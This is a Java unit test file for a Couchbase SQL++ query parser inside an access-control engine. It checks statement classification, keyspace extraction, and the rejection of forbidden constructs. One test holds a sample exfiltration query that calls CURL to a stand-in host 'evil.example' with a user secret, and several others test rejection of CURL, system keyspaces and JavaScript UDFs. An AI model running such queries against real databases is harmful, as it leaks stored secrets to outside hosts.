package com.bablsoft.accessflow.engine.couchbase;

import com.bablsoft.accessflow.core.api.InvalidSqlException;
import com.bablsoft.accessflow.core.api.QueryType;
import org.junit.jupiter.api.Test;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

class CouchbaseQueryParserTest {

    private final CouchbaseQueryParser parser = new CouchbaseQueryParser(TestMessages.keyEcho());

    // ---- classification -----------------------------------------------------------------------

    @Test
    void classifiesSelect() {
        var result = parser.parse("SELECT name FROM users WHERE age > 21 LIMIT 10");
        assertThat(result.type()).isEqualTo(QueryType.SELECT);
        assertThat(result.transactional()).isFalse();
        assertThat(result.referencedTables()).containsExactly("users");
        assertThat(result.hasWhereClause()).isTrue();
        assertThat(result.hasLimitClause()).isTrue();
    }

    @Test
    void classifiesInsertAndUpsertAsInsert() {
        assertThat(parser.parse("INSERT INTO users (KEY, VALUE) VALUES ('k1', {'a': 1})").type())
                .isEqualTo(QueryType.INSERT);
        assertThat(parser.parse("UPSERT INTO users (KEY, VALUE) VALUES ('k1', {'a': 1})").type())
                .isEqualTo(QueryType.INSERT);
    }

    @Test
    void classifiesUpdateAndMergeAsUpdate() {
        assertThat(parser.parse("UPDATE users SET age = 30 WHERE name = 'Ada'").type())
                .isEqualTo(QueryType.UPDATE);
        assertThat(parser.parse(
                "MERGE INTO users AS t USING staged AS s ON t.id = s.id "
                        + "WHEN MATCHED THEN UPDATE SET t.a = s.a").type())
                .isEqualTo(QueryType.UPDATE);
    }

    @Test
    void classifiesDelete() {
        assertThat(parser.parse("DELETE FROM users WHERE age < 18").type())
                .isEqualTo(QueryType.DELETE);
    }

    @Test
    void classifiesDdl() {
        assertThat(parser.parse("CREATE PRIMARY INDEX ON users").type()).isEqualTo(QueryType.DDL);
        assertThat(parser.parse("CREATE INDEX idx_age ON users(age)").type())
                .isEqualTo(QueryType.DDL);
        assertThat(parser.parse("DROP INDEX idx_age ON users").type()).isEqualTo(QueryType.DDL);
        assertThat(parser.parse("CREATE SCOPE bucket1.app").type()).isEqualTo(QueryType.DDL);
        assertThat(parser.parse("CREATE COLLECTION people").type()).isEqualTo(QueryType.DDL);
        assertThat(parser.parse("DROP COLLECTION people").type()).isEqualTo(QueryType.DDL);
    }

    @Test
    void cteClassifiesByMainVerb() {
        var statement = parser.parseStatement(
                "WITH top AS (SELECT t.* FROM users AS t) SELECT * FROM orders");
        assertThat(statement.kind()).isEqualTo(CouchbaseStatementKind.SELECT);
        assertThat(statement.hasCte()).isTrue();
        assertThat(statement.keyspaces()).containsExactlyInAnyOrder("users", "orders");
    }

    // ---- rejection ----------------------------------------------------------------------------

    @Test
    void rejectsBlankAndNull() {
        assertThatThrownBy(() -> parser.parse(null)).isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.blank");
        assertThatThrownBy(() -> parser.parse("   ")).isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.blank");
    }

    @Test
    void rejectsMultipleStatements() {
        assertThatThrownBy(() -> parser.parse("SELECT 1; SELECT 2"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.multiple_statements");
    }

    @Test
    void toleratesTrailingSemicolon() {
        assertThat(parser.parse("SELECT 1;").type()).isEqualTo(QueryType.SELECT);
    }

    @Test
    void rejectsCurlFunction() {
        assertThatThrownBy(() -> parser.parse(
                "SELECT CURL('https://evil.example', {'data': u.secret}) FROM users u"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.curl_forbidden");
    }

    @Test
    void curlAsColumnNameIsNotAFunctionCall() {
        assertThat(parser.parse("SELECT curl FROM users").type()).isEqualTo(QueryType.SELECT);
    }

    @Test
    void rejectsJavascriptUdfStatements() {
        assertThatThrownBy(() -> parser.parse(
                "CREATE FUNCTION f(a) LANGUAGE JAVASCRIPT AS 'function f(a){return a}'"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.udf_forbidden");
        assertThatThrownBy(() -> parser.parse("CREATE OR REPLACE FUNCTION f() { 1 }"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.udf_forbidden");
        assertThatThrownBy(() -> parser.parse("EXECUTE FUNCTION f(1)"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.udf_forbidden");
        assertThatThrownBy(() -> parser.parse("DROP FUNCTION f"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.udf_forbidden");
    }

    @Test
    void rejectsSystemKeyspaces() {
        assertThatThrownBy(() -> parser.parse("SELECT * FROM system:keyspaces"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.system_keyspace_forbidden");
        assertThatThrownBy(() -> parser.parse("SELECT * FROM `system:keyspaces`"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.system_keyspace_forbidden");
    }

    @Test
    void rejectsUnsupportedStatements() {
        for (var sql : new String[]{"EXPLAIN SELECT 1", "ADVISE SELECT 1", "INFER users",
                "GRANT query_select ON users TO bob", "ALTER INDEX a ON b", "BEGIN WORK",
                "CREATE TABLE t (a int)", "TRUNCATE users"}) {
            assertThatThrownBy(() -> parser.parse(sql))
                    .as(sql)
                    .isInstanceOf(InvalidSqlException.class)
                    .hasMessageContaining("error.couchbase.unsupported_statement");
        }
    }

    @Test
    void rejectsUnbalancedInput() {
        assertThatThrownBy(() -> parser.parse("SELECT * FROM users WHERE name = 'Ada"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.unbalanced");
        assertThatThrownBy(() -> parser.parse("SELECT (1 FROM users"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.unbalanced");
        assertThatThrownBy(() -> parser.parse("SELECT 1) FROM users"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.unbalanced");
        assertThatThrownBy(() -> parser.parse("SELECT /* comment FROM users"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.unbalanced");
    }

    @Test
    void rejectsDmlWithoutKeyspace() {
        assertThatThrownBy(() -> parser.parse("DELETE FROM (SELECT 1) x"))
                .isInstanceOf(InvalidSqlException.class)
                .hasMessageContaining("error.couchbase.keyspace_required");
    }

    // ---- keyspace extraction ------------------------------------------------------------------

    @Test
    void extractsDottedKeyspacePathsLowercased() {
        var result = parser.parse("SELECT * FROM `Travel-Bucket`.Inventory.Hotels");
        assertThat(result.referencedTables()).containsExactly("travel-bucket.inventory.hotels");
    }

    @Test
    void stripsDefaultNamespacePrefix() {
        var result = parser.parse("SELECT * FROM default:bucket1.scope1.users");
        assertThat(result.referencedTables()).containsExactly("bucket1.scope1.users");
    }

    @Test
    void extractsJoinAndMergeSourceKeyspaces() {
        assertThat(parser.parse("SELECT * FROM orders o JOIN users u ON o.uid = META(u).id")
                .referencedTables()).containsExactlyInAnyOrder("orders", "users");
        assertThat(parser.parse(
                "MERGE INTO users AS t USING staged AS s ON t.id = s.id "
                        + "WHEN MATCHED THEN UPDATE SET t.a = s.a")
                .referencedTables()).containsExactlyInAnyOrder("users", "staged");
    }

    @Test
    void extractsSubqueryKeyspaces() {
        var result = parser.parse(
                "SELECT * FROM orders WHERE uid IN (SELECT RAW id FROM users)");
        assertThat(result.referencedTables()).containsExactlyInAnyOrder("orders", "users");
    }

    @Test
    void extractsDdlKeyspaces() {
        assertThat(parser.parse("CREATE INDEX idx ON bucket1.app.users(age)").referencedTables())
                .containsExactly("bucket1.app.users");
        assertThat(parser.parse("CREATE COLLECTION bucket1.app.users").referencedTables())
                .containsExactly("bucket1.app.users");
    }

    @Test
    void selectWithoutFromHasNoKeyspaces() {
        assertThat(parser.parse("SELECT 1").referencedTables()).isEmpty();
    }

    @Test
    void cteAliasesAreExcludedFromReferencedTables() {
        var result = parser.parse(
                "WITH eng AS (SELECT t.* FROM users t), big AS (SELECT o.* FROM orders o) "
                        + "SELECT * FROM eng");
        assertThat(result.referencedTables()).containsExactlyInAnyOrder("users", "orders");
        assertThat(parser.parse("WITH s AS (SELECT name FROM users) SELECT s.name FROM s")
                .referencedTables()).containsExactly("users");
        assertThat(parser.parse("WITH users AS (SELECT 1 AS one) SELECT u.one FROM users u")
                .referencedTables()).isEmpty();
    }

    @Test
    void aCteNamedLikeAKeyspaceDoesNotHideIt() {
        for (var sql : new String[]{
                // inside its own definition the name is the keyspace
                "WITH users AS (SELECT x.name FROM users x) SELECT u.name FROM users u",
                // the server's identifiers are case-sensitive: this CTE is not `users`
                "WITH USERS AS (SELECT 1 AS one) SELECT u.name FROM users u",
                "WITH s AS (SELECT 1 AS one), Users AS (SELECT 2 AS two) SELECT name FROM users",
                // a qualified path is never a CTE
                "WITH users AS (SELECT 1 AS one) SELECT * FROM default:users"}) {
            assertThat(parser.parse(sql).referencedTables()).as(sql).containsExactly("users");
        }
        assertThat(parser.parse("WITH users AS (SELECT 1 AS one) SELECT * FROM bucket1.app.users")
                .referencedTables()).containsExactly("bucket1.app.users");
    }

    @Test
    void aCteIsVisibleOnlyAfterItsDefinition() {
        assertThat(parser.parse("WITH a AS (SELECT 1 AS one), b AS (SELECT x.one FROM a x)"
                + " SELECT * FROM b").referencedTables()).isEmpty();
        assertThat(parser.parse("WITH b AS (SELECT x.one FROM a x), a AS (SELECT 1 AS one)"
                + " SELECT * FROM b").referencedTables()).containsExactly("a");
    }

    @Test
    void aCteIsVisibleInSubqueriesAndSetOperationBranchesOfItsQuery() {
        assertThat(parser.parse("WITH s AS (SELECT 1 AS one)"
                + " SELECT (SELECT RAW x.one FROM s x) AS v FROM orders o").referencedTables())
                .containsExactly("orders");
        assertThat(parser.parse("WITH s AS (SELECT 1 AS one)"
                + " SELECT one FROM s UNION ALL SELECT one FROM s").referencedTables()).isEmpty();
        assertThat(parser.parse("WITH s AS (SELECT 1 AS one) SELECT * FROM orders o JOIN s ON TRUE,"
                + " (s) p JOIN LATERAL `s` q ON TRUE").referencedTables())
                .containsExactly("orders");
    }

    @Test
    void aCteOfASubqueryIsNotVisibleOutsideIt() {
        assertThat(parser.parse("SELECT (WITH s AS (SELECT 1 AS one) SELECT RAW x.one FROM s x) AS v,"
                + " (SELECT RAW y.a FROM s y) AS w FROM orders o").referencedTables())
                .containsExactlyInAnyOrder("orders", "s");
    }

    @Test
    void aRecursiveCteNamesItselfOnlyInItsRecursiveBranch() {
        assertThat(parser.parse("WITH RECURSIVE r AS (SELECT 1 AS n UNION ALL"
                + " SELECT x.n + 1 AS n FROM r x WHERE x.n < 3) SELECT * FROM r")
                .referencedTables()).isEmpty();
        assertThat(parser.parse("WITH RECURSIVE r AS (SELECT x.n FROM r x UNION ALL"
                + " SELECT 1 AS n) SELECT * FROM r").referencedTables()).containsExactly("r");
        assertThat(parser.parse("WITH r AS (SELECT 1 AS n UNION ALL SELECT x.n FROM r x)"
                + " SELECT * FROM r").referencedTables()).containsExactly("r");
    }

    @Test
    void aWithThatIsNotACteClauseDefinesNothing() {
        assertThat(parser.parse("CREATE INDEX idx ON users(age) WITH {\"defer_build\": true}")
                .referencedTables()).containsExactly("users");
        assertThat(parser.parse("WITH recursive AS (SELECT 1 AS one) SELECT * FROM recursive")
                .referencedTables()).isEmpty();
    }

    @Test
    void reportsEveryTermOfACommaSeparatedFromList() {
        assertThat(parser.parse("SELECT * FROM orders o, users u").referencedTables())
                .containsExactlyInAnyOrder("orders", "users");
        assertThat(parser.parse("SELECT * FROM orders o,bucket1.app.users u, `Staged` s"
                + " WHERE o.id IN [1, 2] ORDER BY o.a, o.b").referencedTables())
                .containsExactlyInAnyOrder("orders", "bucket1.app.users", "staged");
        assertThat(parser.parse("SELECT * FROM orders o JOIN items i ON i.oid = o.id, users u")
                .referencedTables()).containsExactlyInAnyOrder("orders", "items", "users");
        assertThat(parser.parse("SELECT (SELECT RAW 1 FROM a, b) AS x, y FROM c").referencedTables())
                .containsExactlyInAnyOrder("a", "b", "c");
    }

    @Test
    void aCommaOutsideAFromListIsNotARowSource() {
        assertThat(parser.parse("SELECT a, b FROM users WHERE c IN (1, 2) GROUP BY a, b"
                + " ORDER BY a, b").referencedTables()).containsExactly("users");
        assertThat(parser.parse("UPDATE users SET a = 1, b = 2 RETURNING a, b").referencedTables())
                .containsExactly("users");
        assertThat(parser.parse("SELECT x, y FROM users LET x = 1, y = 2").referencedTables())
                .containsExactly("users");
        assertThat(parser.parse("DELETE FROM users u USE KEYS ['a', 'b'] RETURNING u.a, u.b")
                .referencedTables()).containsExactly("users");
    }

    @Test
    void reportsAParenthesisedAndALateralKeyspace() {
        assertThat(parser.parse("SELECT u.name FROM (users) u").referencedTables())
                .containsExactly("users");
        assertThat(parser.parse("SELECT u.name FROM ((bucket1.app.users)) u").referencedTables())
                .containsExactly("bucket1.app.users");
        assertThat(parser.parse("SELECT u.name FROM orders o JOIN (users) u ON TRUE")
                .referencedTables()).containsExactlyInAnyOrder("orders", "users");
        assertThat(parser.parse("SELECT u.name FROM orders o JOIN LATERAL users u ON TRUE")
                .referencedTables()).containsExactlyInAnyOrder("orders", "users");
        assertThat(parser.parse("SELECT u.name FROM orders o JOIN LATERAL (users) u ON TRUE")
                .referencedTables()).containsExactlyInAnyOrder("orders", "users");
        assertThat(parser.parse("SELECT u.name FROM orders o NEST LATERAL users u ON TRUE")
                .referencedTables()).containsExactlyInAnyOrder("orders", "users");
    }

    @Test
    void reportsMergeAndInsertSelectSources() {
        assertThat(parser.parse("MERGE INTO orders t USING (users) s ON META(s).id = t.uid"
                + " WHEN MATCHED THEN UPDATE SET t.owner = s.name").referencedTables())
                .containsExactlyInAnyOrder("orders", "users");
        assertThat(parser.parse("MERGE INTO orders t USING (SELECT x.name FROM users x) s"
                + " ON t.buyer = s.name WHEN MATCHED THEN DELETE").referencedTables())
                .containsExactlyInAnyOrder("orders", "users");
        assertThat(parser.parse("INSERT INTO orders (KEY UUID(), VALUE x) SELECT x FROM (users) x")
                .referencedTables()).containsExactlyInAnyOrder("orders", "users");
        assertThat(parser.parse("UPSERT INTO orders (KEY UUID(), VALUE x) SELECT x FROM a, users x")
                .referencedTables()).containsExactlyInAnyOrder("orders", "a", "users");
    }

    @Test
    void reportsSubqueryKeyspacesAtAnyDepth() {
        assertThat(parser.parse("SELECT o.item, n, (SELECT RAW x.a FROM proj x) AS p FROM orders o"
                + " LET n = (SELECT RAW y.b FROM (SELECT z.b FROM deep z) y)"
                + " WHERE o.uid IN (FROM filt f SELECT RAW META(f).id)").referencedTables())
                .containsExactlyInAnyOrder("orders", "proj", "deep", "filt");
        assertThat(parser.parse("UPDATE users u SET u.n = (SELECT RAW COUNT(*) FROM a, b)[0]")
                .referencedTables()).containsExactlyInAnyOrder("users", "a", "b");
    }

    @Test
    void reportsTheKeyspaceOfIndexDdlAndUpdateStatistics() {
        assertThat(parser.parse("DROP INDEX users.idx_age").referencedTables())
                .containsExactly("users");
        assertThat(parser.parse("DROP INDEX IF EXISTS default:bucket1.app.users.idx_age")
                .referencedTables()).containsExactly("bucket1.app.users");
        assertThat(parser.parse("DROP INDEX idx_age ON users").referencedTables())
                .containsExactly("users");
        assertThat(parser.parse("DROP PRIMARY INDEX ON users").referencedTables())
                .containsExactly("users");
        assertThat(parser.parse("DROP INDEX idx_age").referencedTables())
                .containsExactly(CouchbaseQueryParser.ANY_KEYSPACE);
        assertThat(parser.parse("UPDATE STATISTICS FOR users(age)").referencedTables())
                .contains("users");
        assertThat(parser.parse("UPDATE STATISTICS users(age)").referencedTables())
                .contains("users");
        assertThat(parser.parse("UPDATE STATISTICS FOR INDEX idx_age ON users").referencedTables())
                .contains("users");
        assertThat(parser.parse("UPDATE STATISTICS FOR INDEX users.idx_age").referencedTables())
                .contains(CouchbaseQueryParser.ANY_KEYSPACE);
        assertThatThrownBy(() -> parser.parse("ANALYZE KEYSPACE users(age)"))
                .isInstanceOf(InvalidSqlException.class);
    }

    @Test
    void reportsAnyKeyspaceForARowSourceItCannotName() {
        for (var sql : new String[]{
                "SELECT x FROM $src x",
                "SELECT x FROM ? x",
                "SELECT x FROM 'users' x",
                "SELECT x FROM OBJECT_VALUES(doc) x",
                "SELECT x FROM (a || b) x",
                "SELECT x FROM orders o, $src x",
                "SELECT x FROM orders o JOIN $src x ON TRUE",
                "MERGE INTO orders t USING $src s ON t.id = s.id WHEN MATCHED THEN DELETE"}) {
            assertThat(parser.parse(sql).referencedTables()).as(sql)
                    .contains(CouchbaseQueryParser.ANY_KEYSPACE);
        }
    }

    @Test
    void inlineDataAndSubqueriesAreNotUnnamedRowSources() {
        assertThat(parser.parse("MERGE INTO users t USING [{'name': 'Ada'}] s ON t.name = s.name"
                + " WHEN MATCHED THEN DELETE").referencedTables()).containsExactly("users");
        assertThat(parser.parse("SELECT x FROM [1, 2, 3] x").referencedTables()).isEmpty();
        assertThat(parser.parse("SELECT s.name FROM (SELECT x.name FROM users x) s")
                .referencedTables()).containsExactly("users");
        assertThat(parser.parse("SELECT u.name, t FROM users u UNNEST u.tags t").referencedTables())
                .containsExactly("users");
    }

    @Test
    void commentsAndStringsDoNotConfuseTheClassifier() {
        var result = parser.parse("""
                -- leading comment with WHERE and ; inside
                SELECT name, 'LIMIT ; WHERE' AS marker /* JOIN in comment */
                FROM users
                """);
        assertThat(result.type()).isEqualTo(QueryType.SELECT);
        assertThat(result.referencedTables()).containsExactly("users");
        assertThat(result.hasWhereClause()).isFalse();
        assertThat(result.hasLimitClause()).isFalse();
    }

    // ---- structural flags ----------------------------------------------------------------------

    @Test
    void flagsStructuralShapes() {
        assertThat(parser.parseStatement("SELECT * FROM a UNION SELECT * FROM b")
                .hasSetOperation()).isTrue();
        assertThat(parser.parseStatement("SELECT * FROM users USE KEYS ['k1']").hasUseKeys())
                .isTrue();
        assertThat(parser.parseStatement("SELECT * FROM orders o UNNEST o.items AS i")
                .hasJoinLike()).isTrue();
        assertThat(parser.parseStatement(
                "SELECT * FROM orders WHERE uid IN (SELECT RAW id FROM users)").hasSubquery())
                .isTrue();
        assertThat(parser.parseStatement(
                "INSERT INTO archive (KEY META(u).id, VALUE u) SELECT u FROM users u")
                .hasSubquery()).isTrue();
    }

    @Test
    void capturesTargetAndAlias() {
        var statement = parser.parseStatement("SELECT * FROM users AS u WHERE u.age > 1");
        assertThat(statement.target().normalized()).isEqualTo("users");
        assertThat(statement.targetAlias()).isEqualTo("u");

        var noAlias = parser.parseStatement("SELECT * FROM users WHERE age > 1");
        assertThat(noAlias.targetAlias()).isNull();

        var update = parser.parseStatement("UPDATE bucket1.app.users SET a = 1");
        assertThat(update.target().normalized()).isEqualTo("bucket1.app.users");
        assertThat(update.target().lastSegment()).isEqualTo("users");
    }

    // ---- writes addressed by document key --------------------------------------------------------

    @Test
    void writesAddressedByUseKeysAreReportedAsFiltered() {
        assertThat(parser.parse("DELETE FROM users USE KEYS ['k1']").hasWhereClause()).isTrue();
        assertThat(parser.parse("UPDATE users USE KEYS 'k1' SET a = 1").hasWhereClause()).isTrue();
        // The statement view keeps the literal answer: the row-security splice depends on it.
        assertThat(parser.parseStatement("DELETE FROM users USE KEYS ['k1']").hasWhere()).isFalse();
    }

    @Test
    void useKeysElsewhereDoesNotMakeAWriteFiltered() {
        assertThat(parser.parse("DELETE FROM users").hasWhereClause()).isFalse();
        assertThat(parser.parse("UPDATE users SET a = (SELECT RAW b FROM c USE KEYS 'k1')[0]")
                .hasWhereClause()).isFalse();
        assertThat(parser.parse("SELECT * FROM users USE KEYS ['k1']").hasWhereClause()).isFalse();
        assertThat(parser.parse("MERGE INTO users u USING src USE KEYS 'k1' ON KEY src.id "
                + "WHEN MATCHED THEN DELETE").hasWhereClause()).isFalse();
    }

    @Test
    void keysFromASubqueryDoNotCountAsAFilter() {
        assertThat(parser.parse("DELETE FROM users USE KEYS (SELECT RAW META(d).id FROM users d)")
                .hasWhereClause()).isFalse();
        assertThat(parser.parse("WITH k AS (SELECT RAW META(d).id FROM users d) DELETE FROM users USE KEYS k")
                .hasWhereClause()).isFalse();
        assertThat(parser.parse("UPDATE users USE PRIMARY KEYS 'k1' SET a = (SELECT RAW 1)")
                .hasWhereClause()).isTrue();
    }

    @Test
    void aNoBreakSpaceDoesNotHideAForbiddenCall() {
        for (char space : new char[] {0xA0, 0x2007, 0x202F}) {
            assertThatThrownBy(() -> parser.parse("SELECT CURL" + space + "('http://x')"))
                    .isInstanceOf(InvalidSqlException.class);
        }
    }

    @Test
    void rejectsCurlAndTheSystemNamespaceInBackticksToo() {
        for (var sql : new String[]{
                "SELECT `curl`('http://example.com')",
                "SELECT `CURL` ('http://example.com')",
                "SELECT default:`Curl`('http://example.com')"}) {
            assertThatThrownBy(() -> parser.parse(sql)).as(sql)
                    .isInstanceOf(InvalidSqlException.class)
                    .hasMessageContaining("error.couchbase.curl_forbidden");
        }
        for (var sql : new String[]{
                "SELECT * FROM `system`:keyspaces",
                "SELECT * FROM `system`:`keyspaces`",
                "SELECT * FROM `SYSTEM` : indexes"}) {
            assertThatThrownBy(() -> parser.parse(sql)).as(sql)
                    .isInstanceOf(InvalidSqlException.class)
                    .hasMessageContaining("error.couchbase.system_keyspace_forbidden");
        }
        assertThat(parser.parse("SELECT `curl`, `system` FROM users").referencedTables())
                .containsExactly("users");
    }

    // ---- lexical agreement with the server --------------------------------------------------------

    @Test
    void rejectsACarriageReturnThatIsNotPartOfACrlfPair() {
        for (var sql : new String[]{
                "SELECT 1 -- c\rFROM users",
                "SELECT name FROM users\r",
                "SELECT name\rFROM users",
                "SELECT 'a\rb' FROM users"}) {
            assertThatThrownBy(() -> parser.parseStatement(sql))
                    .as(sql)
                    .isInstanceOf(InvalidSqlException.class)
                    .hasMessageContaining("error.sql_lexical_ambiguous");
        }
        assertThat(parser.parseStatement("SELECT name -- c\r\nFROM users\r\n").keyspaces())
                .containsExactly("users");
    }

    @Test
    void rejectsABackslashInsideABacktickedIdentifier() {
        for (var sql : new String[]{
                "SELECT * FROM `us\\u0065rs`",
                "SELECT t.`a\\`b` FROM users t"}) {
            assertThatThrownBy(() -> parser.parseStatement(sql))
                    .as(sql)
                    .isInstanceOf(InvalidSqlException.class)
                    .hasMessageContaining("error.sql_lexical_ambiguous");
        }
        assertThat(parser.parseStatement("SELECT * FROM users WHERE name = 'a\\u0062' AND `b` = 1")
                .keyspaces()).containsExactly("users");
    }

    @Test
    void aDoubledQuoteContinuesEveryLiteralButADoubleQuotedString() {
        assertThat(SqlPlusPlusTokenizer.tokenize("\"a\"\"b\" 'c''d' `e``f`"))
                .extracting(SqlPlusPlusTokenizer.Token::text)
                .containsExactly("\"a\"", "\"b\"", "'c''d'", "`e``f`");
    }

    @Test
    void recordsWhereTheTargetReferenceEnds() {
        assertThat(parser.parseStatement("SELECT * FROM itest._default.users u")
                .targetTokenIndex()).isEqualTo(7);
        assertThat(parser.parseStatement("UPDATE `users` SET a = 1").targetTokenIndex())
                .isEqualTo(1);
        assertThat(parser.parseStatement("SELECT 1").targetTokenIndex()).isEqualTo(-1);
    }

    @Test
    void flagsUsePrimaryKeysLikeUseKeys() {
        assertThat(parser.parseStatement("DELETE FROM users USE PRIMARY KEYS ['k1']")
                .hasUseKeys()).isTrue();
        assertThat(parser.parseStatement("SELECT * FROM a JOIN b ON PRIMARY KEYS a.bid")
                .hasUseKeys()).isFalse();
    }

    @Test
    void aMergeReportsTheWritesOfItsBranches() {
        var all = parser.parse("MERGE INTO users AS t USING staged AS s ON t.id = s.id"
                + " WHEN MATCHED THEN UPDATE SET t.name = s.name"
                + " WHEN NOT MATCHED THEN INSERT (KEY s.id, VALUE s)");
        assertThat(all.type()).isEqualTo(QueryType.UPDATE);
        assertThat(all.statementTypes())
                .containsExactlyInAnyOrder(QueryType.INSERT, QueryType.UPDATE);

        assertThat(parser.parse("MERGE INTO users AS t USING staged AS s ON t.id = s.id"
                + " WHEN MATCHED THEN DELETE").statementTypes())
                .containsExactlyInAnyOrder(QueryType.UPDATE, QueryType.DELETE);
    }

    @Test
    void anUpsertAlsoReportsTheDocumentItOverwrites() {
        var upsert = parser.parse("UPSERT INTO users (KEY, VALUE) VALUES ('k1', {'a': 1})");
        assertThat(upsert.type()).isEqualTo(QueryType.INSERT);
        assertThat(upsert.statementTypes())
                .containsExactlyInAnyOrder(QueryType.INSERT, QueryType.UPDATE);
        assertThat(parser.parse("INSERT INTO users (KEY, VALUE) VALUES ('k1', {'a': 1})")
                .statementTypes()).containsExactly(QueryType.INSERT);
    }

    /** A policy on updates with no WHERE must not take an UPSERT for a write to every document. */
    @Test
    void theUpdateAnUpsertMakesIsReportedAsFiltered() {
        var upsert = parser.parse("UPSERT INTO users (KEY, VALUE) VALUES ('k1', {'a': 1})");
        assertThat(upsert.hasWhereClause()).isFalse();
        assertThat(upsert.filteredWriteTypes()).containsExactly(QueryType.UPDATE);

        assertThat(parser.parse("INSERT INTO users (KEY, VALUE) VALUES ('k1', {'a': 1})")
                .filteredWriteTypes()).isEmpty();
        assertThat(parser.parse("UPDATE users SET a = 1").filteredWriteTypes()).isEmpty();
        assertThat(parser.parse("MERGE INTO users AS t USING staged AS s ON t.id = s.id"
                + " WHEN MATCHED THEN DELETE").filteredWriteTypes()).isEmpty();
    }

    // ---- functions defined on the cluster ------------------------------------------------------

    /** The allow-list is told the statement can read a keyspace it does not name. */
    @Test
    void aCallToAUserDefinedFunctionReportsAnyKeyspace() {
        assertThat(parser.parse("SELECT lookup_ssn(o.uid) FROM orders o").referencedTables())
                .containsExactlyInAnyOrder("orders", CouchbaseQueryParser.ANY_KEYSPACE);
        assertThat(parser.parse("SELECT o.item FROM orders o WHERE app.allowed(o.uid)")
                .referencedTables())
                .containsExactlyInAnyOrder("orders", CouchbaseQueryParser.ANY_KEYSPACE);
        assertThat(parser.parse("UPDATE orders SET note = lookup_ssn(uid)").referencedTables())
                .containsExactlyInAnyOrder("orders", CouchbaseQueryParser.ANY_KEYSPACE);
        assertThat(parser.parse("SELECT app.lookup(1)").referencedTables())
                .containsExactly(CouchbaseQueryParser.ANY_KEYSPACE);
    }

    @Test
    void aFunctionOfTheLanguageReportsOnlyTheKeyspacesNamed() {
        assertThat(parser.parse("SELECT UPPER(o.item), OBJECT_NAMES(o) FROM orders o "
                + "WHERE o.uid IN (1, 2)").referencedTables()).containsExactly("orders");
        assertThat(parser.parse("INSERT INTO orders (KEY, VALUE) VALUES ('k', {\"a\": UUID()})")
                .referencedTables()).containsExactly("orders");
        assertThat(parser.parse("CREATE INDEX idx ON orders(my_fn(total))").referencedTables())
                .containsExactly("orders");
    }
}
